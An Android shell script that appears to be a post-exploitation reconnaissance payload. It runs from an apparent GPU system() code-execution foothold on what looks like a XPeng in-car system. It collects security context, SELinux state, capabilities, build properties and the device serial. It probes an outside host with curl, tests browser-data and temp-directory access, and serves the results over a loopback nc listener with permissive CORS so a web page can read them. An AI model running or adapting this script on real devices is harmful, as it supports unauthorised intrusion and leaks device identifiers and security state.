#!/system/bin/sh
# Item 16 iteration 21 read-only collector and bounded loopback HTTP result channel.
# Runs as /system/bin/sh from the GPU system() context (uid 10076 on 848b1996).

T=/system/bin/toybox
PORT=39087
LIFETIME=20
ONE=""

jstr() {
  ONE=$(printf '%s' "$1" | "$T" tr '\r\n\t' '   ' | "$T" sed 's/\\/\\\\/g; s/"/\\"/g')
  printf '"%s"' "$ONE"
}

jnum() {
  case "$1" in
    ''|*[!0-9]*) printf 'null' ;;
    *) printf '%s' "$1" ;;
  esac
}

jbool() {
  if [ "$1" = "1" ]; then printf 'true'; else printf 'false'; fi
}

field() {
  key=$1
  data=$2
  printf '%s\n' "$data" | "$T" sed -n "s/^[[:space:]]*$key=//p" | "$T" head -n 1 | "$T" tr -d '\r'
}

SHELL_PID=$$
COLLECTED_S=$(date +%s 2>/dev/null)
case "$COLLECTED_S" in ''|*[!0-9]*) COLLECTED_S=0 ;; esac
COLLECTED_MS="${COLLECTED_S}000"
COLLECTED_AT=$(date 2>&1)
ID_OUT=$(id 2>&1)
UID_VALUE=$(id -u 2>/dev/null)
[ -n "$UID_VALUE" ] || UID_VALUE=$("$T" sed -n 's/^Uid:[[:space:]]*\([0-9][0-9]*\).*/\1/p' /proc/$$/status 2>/dev/null | "$T" head -n 1)
CONTEXT=$(cat /proc/$$/attr/current 2>&1)
STATUS=$(cat /proc/$$/status 2>/dev/null)
SECCOMP=$(printf '%s\n' "$STATUS" | "$T" sed -n 's/^Seccomp:[[:space:]]*//p')
NO_NEW_PRIVS=$(printf '%s\n' "$STATUS" | "$T" sed -n 's/^NoNewPrivs:[[:space:]]*//p')
CAP_EFF=$(printf '%s\n' "$STATUS" | "$T" sed -n 's/^CapEff:[[:space:]]*//p')
SECCOMP=$(printf '%s' "$SECCOMP" | "$T" tr -d ' \r\n')
NO_NEW_PRIVS=$(printf '%s' "$NO_NEW_PRIVS" | "$T" tr -d ' \r\n')
CAP_EFF=$(printf '%s' "$CAP_EFF" | "$T" tr -d ' \r\n')

SELINUX_VALUE=$(cat /sys/fs/selinux/enforce 2>/dev/null)
case "$SELINUX_VALUE" in
  1) SELINUX_MODE=Enforcing ;;
  0) SELINUX_MODE=Permissive ;;
  *) SELINUX_MODE=unknown ;;
esac
GETENFORCE_OUT=$(getenforce 2>&1)

gp() {
  getprop "$1" 2>/dev/null
}

TOOLS_JSON="{"
TOOL_SEP=""
for tool in curl nc toybox sh id getprop dumpsys pm am input cmd timeout base64; do
  tool_path=$(command -v "$tool" 2>/dev/null | "$T" head -n 1)
  TOOLS_JSON="$TOOLS_JSON$TOOL_SEP\"$tool\":$(jstr "$tool_path")"
  TOOL_SEP=","
done
TOOLS_JSON="$TOOLS_JSON}"

CURL_VERSION=$(curl --version 2>&1 | "$T" head -n 1)
TOYBOX_VERSION=$("$T" --version 2>&1 | "$T" head -n 1)
SHELL_VERSION=${KSH_VERSION:-}

NET_RAW=$(curl -sS -o /dev/null -w '%{http_code}|%{time_total}|%{remote_ip}' --max-time 8 https://bbingocn.github.io/p/ 2>&1)
NET_RC=$?
NET_HTTP=000
NET_TIME=""
NET_IP=""
if [ "$NET_RC" -eq 0 ]; then
  NET_HTTP=$(printf '%s' "$NET_RAW" | "$T" cut -d'|' -f1)
  NET_TIME=$(printf '%s' "$NET_RAW" | "$T" cut -d'|' -f2)
  NET_IP=$(printf '%s' "$NET_RAW" | "$T" cut -d'|' -f3)
fi

QWEN_PATH_RAW=$("$T" timeout 10 /system/bin/pm path com.tongyi.intl 2>&1)
QWEN_PATH_RC=$?
QWEN_PRESENT=0
case "$QWEN_PATH_RAW" in package:*) QWEN_PRESENT=1 ;; esac
QWEN_PATH=$(printf '%s\n' "$QWEN_PATH_RAW" | "$T" grep '^package:' | "$T" head -n 1)
QWEN_DUMP=$("$T" timeout 10 /system/bin/dumpsys package com.tongyi.intl 2>&1)
QWEN_DUMP_RC=$?
QWEN_VERSION=$(field versionName "$QWEN_DUMP" | "$T" cut -d' ' -f1)
QWEN_VERSION_CODE=$(printf '%s\n' "$QWEN_DUMP" | "$T" sed -n 's/.*versionCode=\([0-9][0-9]*\).*/\1/p')
QWEN_VERSION_CODE=$(printf '%s\n' "$QWEN_VERSION_CODE" | "$T" head -n 1)
QWEN_MIN_SDK=$(printf '%s\n' "$QWEN_DUMP" | "$T" sed -n 's/.*minSdk=\([0-9][0-9]*\).*/\1/p')
QWEN_MIN_SDK=$(printf '%s\n' "$QWEN_MIN_SDK" | "$T" head -n 1)
QWEN_TARGET_SDK=$(printf '%s\n' "$QWEN_DUMP" | "$T" sed -n 's/.*targetSdk=\([0-9][0-9]*\).*/\1/p')
QWEN_TARGET_SDK=$(printf '%s\n' "$QWEN_TARGET_SDK" | "$T" head -n 1)
QWEN_CODE_PATH=$(field codePath "$QWEN_DUMP")
QWEN_USER_ID=$(field userId "$QWEN_DUMP")
QWEN_ABI=$(field primaryCpuAbi "$QWEN_DUMP")

BROWSER_DUMP=$("$T" timeout 10 /system/bin/dumpsys package com.xp.xpbrowser 2>&1)
BROWSER_DUMP_RC=$?
BROWSER_VERSION=$(field versionName "$BROWSER_DUMP" | "$T" cut -d' ' -f1)
BROWSER_VERSION_CODE=$(printf '%s\n' "$BROWSER_DUMP" | "$T" sed -n 's/.*versionCode=\([0-9][0-9]*\).*/\1/p')
BROWSER_VERSION_CODE=$(printf '%s\n' "$BROWSER_VERSION_CODE" | "$T" head -n 1)
BROWSER_USER_ID=$(field userId "$BROWSER_DUMP")

BROWSER_DATA_READABLE=0
BROWSER_DATA_WRITABLE=0
LOCAL_TMP_READABLE=0
LOCAL_TMP_WRITABLE=0
DOWNLOAD_WRITABLE=0
[ -r /data/data/com.xp.xpbrowser ] && BROWSER_DATA_READABLE=1
[ -w /data/data/com.xp.xpbrowser ] && BROWSER_DATA_WRITABLE=1
[ -r /data/local/tmp ] && LOCAL_TMP_READABLE=1
[ -w /data/local/tmp ] && LOCAL_TMP_WRITABLE=1
[ -w /sdcard/Download ] && DOWNLOAD_WRITABLE=1

EXEC_JSON=$(printf '{"shell_pid":%s,"uid":%s,"id":%s,"context":%s,"seccomp":%s,"no_new_privs":%s,"cap_eff":%s}' \
  "$(jnum "$SHELL_PID")" "$(jnum "$UID_VALUE")" "$(jstr "$ID_OUT")" "$(jstr "$CONTEXT")" \
  "$(jstr "$SECCOMP")" "$(jstr "$NO_NEW_PRIVS")" "$(jstr "$CAP_EFF")")

SYSTEM_JSON=$(printf '{"fingerprint":%s,"display_id":%s,"build_date":%s,"release":%s,"sdk":%s,"security_patch":%s,"build_type":%s,"build_tags":%s,"debuggable":%s,"secure":%s,"adb_secure":%s,"model":%s,"device":%s,"manufacturer":%s,"abi":%s,"boot_id":%s,"serial":%s}' \
  "$(jstr "$(gp ro.build.fingerprint)")" "$(jstr "$(gp ro.build.display.id)")" \
  "$(jstr "$(gp ro.build.date)")" "$(jstr "$(gp ro.build.version.release)")" \
  "$(jstr "$(gp ro.build.version.sdk)")" "$(jstr "$(gp ro.build.version.security_patch)")" \
  "$(jstr "$(gp ro.build.type)")" "$(jstr "$(gp ro.build.tags)")" \
  "$(jstr "$(gp ro.debuggable)")" "$(jstr "$(gp ro.secure)")" \
  "$(jstr "$(gp ro.adb.secure)")" "$(jstr "$(gp ro.product.model)")" \
  "$(jstr "$(gp ro.product.device)")" "$(jstr "$(gp ro.product.manufacturer)")" \
  "$(jstr "$(gp ro.product.cpu.abi)")" "$(jstr "$(cat /proc/sys/kernel/random/boot_id 2>/dev/null)")" \
  "$(jstr "$(gp ro.serialno)")")

VERSIONS_JSON=$(printf '{"curl":%s,"toybox":%s,"sh":%s}' \
  "$(jstr "$CURL_VERSION")" "$(jstr "$TOYBOX_VERSION")" "$(jstr "$SHELL_VERSION")")

NETWORK_JSON=$(printf '{"method":"curl|sh","probe_url":"https://bbingocn.github.io/p/","curl_probe_rc":%s,"http_code":%s,"time_total":%s,"remote_ip":%s,"output":%s}' \
  "$(jnum "$NET_RC")" "$(jstr "$NET_HTTP")" "$(jstr "$NET_TIME")" "$(jstr "$NET_IP")" "$(jstr "$NET_RAW")")

QWEN_JSON=$(printf '{"installed":%s,"pm_path":%s,"pm_path_rc":%s,"dumpsys_rc":%s,"version_name":%s,"version_code":%s,"min_sdk":%s,"target_sdk":%s,"code_path":%s,"user_id":%s,"primary_cpu_abi":%s}' \
  "$(jbool "$QWEN_PRESENT")" "$(jstr "$QWEN_PATH")" "$(jnum "$QWEN_PATH_RC")" "$(jnum "$QWEN_DUMP_RC")" \
  "$(jstr "$QWEN_VERSION")" "$(jstr "$QWEN_VERSION_CODE")" "$(jstr "$QWEN_MIN_SDK")" \
  "$(jstr "$QWEN_TARGET_SDK")" "$(jstr "$QWEN_CODE_PATH")" "$(jstr "$QWEN_USER_ID")" "$(jstr "$QWEN_ABI")")

BROWSER_JSON=$(printf '{"package":"com.xp.xpbrowser","dumpsys_rc":%s,"version_name":%s,"version_code":%s,"user_id":%s}' \
  "$(jnum "$BROWSER_DUMP_RC")" "$(jstr "$BROWSER_VERSION")" "$(jstr "$BROWSER_VERSION_CODE")" "$(jstr "$BROWSER_USER_ID")")

POLICY_JSON=$(printf '{"selinux":%s,"selinux_raw":%s,"getenforce_output":%s,"build_type":%s,"build_tags":%s,"debuggable":%s,"secure":%s,"adb_secure":%s,"xpbrowser_debugable":%s,"repairmode":%s,"browser_data_readable":%s,"browser_data_writable":%s,"local_tmp_readable":%s,"local_tmp_writable":%s,"download_writable":%s,"qwen_pm_path_rc":%s,"qwen_dumpsys_rc":%s}' \
  "$(jstr "$SELINUX_MODE")" "$(jstr "$SELINUX_VALUE")" "$(jstr "$GETENFORCE_OUT")" \
  "$(jstr "$(gp ro.build.type)")" "$(jstr "$(gp ro.build.tags)")" "$(jstr "$(gp ro.debuggable)")" \
  "$(jstr "$(gp ro.secure)")" "$(jstr "$(gp ro.adb.secure)")" \
  "$(jstr "$(gp sys.xiaopeng.xpbrowser_debugable)")" "$(jstr "$(gp persist.sys.xiaopeng.repairmode)")" \
  "$(jbool "$BROWSER_DATA_READABLE")" "$(jbool "$BROWSER_DATA_WRITABLE")" \
  "$(jbool "$LOCAL_TMP_READABLE")" "$(jbool "$LOCAL_TMP_WRITABLE")" "$(jbool "$DOWNLOAD_WRITABLE")" \
  "$(jnum "$QWEN_PATH_RC")" "$(jnum "$QWEN_DUMP_RC")")

SCRIPT_JSON=$(printf '{"version":"21","result_port":%s,"listener_lifetime_s":%s,"writes_files":false}' "$PORT" "$LIFETIME")

BODY=$(printf '{"protocol":"xp5-diag-21","ok":true,"collected_at_ms":%s,"collected_at":%s,"execution":%s,"system":%s,"path":%s,"tools":%s,"versions":%s,"network":%s,"qwen":%s,"browser":%s,"policy":%s,"script":%s}' \
  "$(jnum "$COLLECTED_MS")" "$(jstr "$COLLECTED_AT")" "$EXEC_JSON" "$SYSTEM_JSON" "$(jstr "$PATH")" \
  "$TOOLS_JSON" "$VERSIONS_JSON" "$NETWORK_JSON" "$QWEN_JSON" "$BROWSER_JSON" "$POLICY_JSON" "$SCRIPT_JSON")

[ -n "$BODY" ] || exit 1
export XP5_BODY="$BODY"
XP5_LEN=$(printf '%s' "$BODY" | "$T" wc -c | "$T" tr -d ' \r\n')
export XP5_LEN
XP5_RESPONSE_FMT='HTTP/1.1 200 OK\r\nContent-Type: application/json; charset=utf-8\r\nContent-Length: %s\r\nAccess-Control-Allow-Origin: *\r\nAccess-Control-Allow-Private-Network: true\r\nAccess-Control-Allow-Methods: GET, OPTIONS\r\nAccess-Control-Allow-Headers: *\r\nCache-Control: no-store\r\nConnection: close\r\n\r\n%s'
export XP5_RESPONSE_FMT

( "$T" timeout "$LIFETIME" "$T" nc -s 127.0.0.1 -p "$PORT" -L /system/bin/sh -c 'printf "$XP5_RESPONSE_FMT" "$XP5_LEN" "$XP5_BODY"' </dev/null >/dev/null 2>&1 & )
exit 0
